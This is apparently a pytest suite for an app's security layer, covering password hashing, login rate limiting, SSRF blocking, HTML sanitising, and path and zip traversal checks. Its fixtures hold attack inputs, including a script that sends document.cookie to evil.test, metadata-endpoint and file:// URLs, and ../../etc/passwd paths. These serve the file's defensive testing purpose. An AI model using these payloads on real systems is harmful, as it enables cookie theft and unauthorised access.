from __future__ import annotations

import zipfile
from pathlib import Path

import httpx
import pytest

from app.security import (
    LoginRateLimiter,
    SecurityError,
    hash_password,
    safe_media_path,
    safe_stream_get,
    sanitize_html,
    validate_model_endpoint_url,
    validate_outbound_url,
    validate_zip_member,
    verify_password,
)


def test_argon2id_password_hash_and_verify():
    h = hash_password("MyStrongPass123!")
    assert h.startswith("$argon2id$")
    assert verify_password(h, "MyStrongPass123!") is True
    assert verify_password(h, "WrongPass123!") is False
    with pytest.raises(ValueError):
        hash_password("short")


def test_login_rate_limiter_exponential_backoff():
    limiter = LoginRateLimiter(max_failures=5, base_lockout_seconds=30, max_lockout_seconds=1800)
    t = 1000.0
    for _i in range(4):
        assert limiter.record_failure("1.2.3.4", now=t) == 0
        assert limiter.check_locked("1.2.3.4", now=t) == 0
    # 5th failure triggers 30s lock
    assert limiter.record_failure("1.2.3.4", now=t) == 30
    assert limiter.check_locked("1.2.3.4", now=t + 10) > 0
    # 6th failure triggers 60s lock
    assert limiter.record_failure("1.2.3.4", now=t + 31) == 60
    limiter.record_success("1.2.3.4")
    assert limiter.check_locked("1.2.3.4", now=t + 31) == 0


@pytest.mark.parametrize(
    "bad_url,fake_ips",
    [
        ("file:///etc/passwd", ["93.184.216.34"]),
        ("gopher://example.com:70/1", ["93.184.216.34"]),
        ("http://127.0.0.1:8080/admin", ["127.0.0.1"]),
        ("http://10.0.0.1/router", ["10.0.0.1"]),
        ("http://172.16.5.9/fnos", ["172.16.5.9"]),
        ("http://192.168.10.20:5666", ["192.168.10.20"]),
        ("http://169.254.169.254/latest/meta-data/", ["169.254.169.254"]),
        ("http://[::1]/secret", ["::1"]),
        ("http://[::ffff:127.0.0.1]/secret", ["::ffff:127.0.0.1"]),
        ("http://[fe80::1]/linklocal", ["fe80::1"]),
        ("http://[fc00::1]/ula", ["fc00::1"]),
        ("http://100.64.0.1/cgnat", ["100.64.0.1"]),
        ("http://localhost:8787/", ["127.0.0.1"]),
        ("https://evil.example/rebind", ["93.184.216.34", "192.168.1.1"]),
        ("https://user:pass@example.com/img.jpg", ["93.184.216.34"]),
    ],
)
def test_ssrf_blocks_private_loopback_metadata_and_schemes(bad_url: str, fake_ips: list[str]):
    with pytest.raises(SecurityError):
        validate_outbound_url(bad_url, resolver=lambda _h, _p: fake_ips)


def test_ssrf_allows_public_https():
    ok = validate_outbound_url("https://pic.zhimg.com/abc.jpg", resolver=lambda _h, _p: ["1.1.1.1"])
    assert ok == "https://pic.zhimg.com/abc.jpg"


def test_ssrf_allows_transparent_fakeip_for_public_domain_but_blocks_literal_and_lan():
    # OpenClash/Mihomo transparent proxy maps public domains to 198.18.0.0/15
    ok = validate_outbound_url("https://pbs.twimg.com/media/abc.jpg", resolver=lambda _h, _p: ["198.18.1.88"])
    assert ok == "https://pbs.twimg.com/media/abc.jpg"
    # Direct literal IP in 198.18.0.0/15 must still be blocked
    with pytest.raises(SecurityError):
        validate_outbound_url("http://198.18.1.88/secret", resolver=lambda _h, _p: ["198.18.1.88"])
    # Real LAN / metadata IPs must still be blocked even for public domains
    with pytest.raises(SecurityError):
        validate_outbound_url("https://pbs.twimg.com/media/abc.jpg", resolver=lambda _h, _p: ["192.168.1.100"])


def test_model_endpoint_allows_lan_but_blocks_cloud_imds():
    ok = validate_model_endpoint_url("http://192.168.1.10:11434/", resolver=lambda _h, _p: ["192.168.1.10"])
    assert ok == "http://192.168.1.10:11434"
    with pytest.raises(SecurityError):
        validate_model_endpoint_url("http://169.254.169.254/latest", resolver=lambda _h, _p: ["169.254.169.254"])


@pytest.mark.asyncio
async def test_ssrf_blocks_302_redirect_into_lan():
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.host == "public.example":
            return httpx.Response(302, headers={"Location": "http://192.168.1.1/admin"})
        return httpx.Response(200, content=b"secret-lan-data")

    transport = httpx.MockTransport(handler)

    def resolver(host: str, _port: int) -> list[str]:
        return ["93.184.216.34"] if host == "public.example" else ["192.168.1.1"]

    async with httpx.AsyncClient(transport=transport) as client:
        with pytest.raises(SecurityError, match="SSRF"):
            await safe_stream_get(client, "https://public.example/pic.jpg", resolver=resolver)


def test_html_sanitizer_strips_xss_and_rewrites_external_images():
    malicious = (
        '<p onclick="alert(1)">安全正文</p>'
        '<script>fetch("https://evil.test/?c="+document.cookie)</script>'
        '<iframe src="https://evil.test"></iframe>'
        '<a href="javascript:alert(2)">恶意链接</a>'
        '<a href="https://example.com/post">正常链接</a>'
        '<img src="https://pic.zhimg.com/a.jpg" onerror="alert(3)">'
        '<svg onload="alert(4)"><script>alert(5)</script></svg>'
    )
    cleaned = sanitize_html(malicious, image_url_rewriter=lambda u: f"/api/v1/media/proxy?url={u}")
    assert "<script" not in cleaned.lower()
    assert "<iframe" not in cleaned.lower()
    assert "<svg" not in cleaned.lower()
    assert "onclick" not in cleaned.lower()
    assert "onerror" not in cleaned.lower()
    assert "javascript:" not in cleaned.lower()
    assert "安全正文" in cleaned
    assert 'href="https://example.com/post"' in cleaned
    assert 'rel="noopener noreferrer nofollow"' in cleaned
    assert 'src="/api/v1/media/proxy?url=https://pic.zhimg.com/a.jpg"' in cleaned
    assert 'src="https://pic.zhimg.com' not in cleaned


def test_safe_media_path_blocks_traversal(tmp_path: Path):
    valid_hash = "a" * 64
    p = safe_media_path(tmp_path, valid_hash, "webp")
    assert p.is_relative_to(tmp_path.resolve())
    with pytest.raises(SecurityError):
        safe_media_path(tmp_path, "../" + "a" * 61, "jpg")
    with pytest.raises(SecurityError):
        safe_media_path(tmp_path, valid_hash, "exe")


def test_zip_validation_blocks_traversal_and_zip_bomb():
    bad_info = zipfile.ZipInfo("../../etc/passwd")
    bad_info.file_size = 100
    bad_info.compress_size = 50
    with pytest.raises(SecurityError):
        validate_zip_member(bad_info, accumulated_bytes=0)

    bomb_info = zipfile.ZipInfo("records.jsonl")
    bomb_info.file_size = 200 * 1024 * 1024
    bomb_info.compress_size = 500 * 1024  # 400x ratio
    with pytest.raises(SecurityError, match="炸弹"):
        validate_zip_member(bomb_info, accumulated_bytes=0)
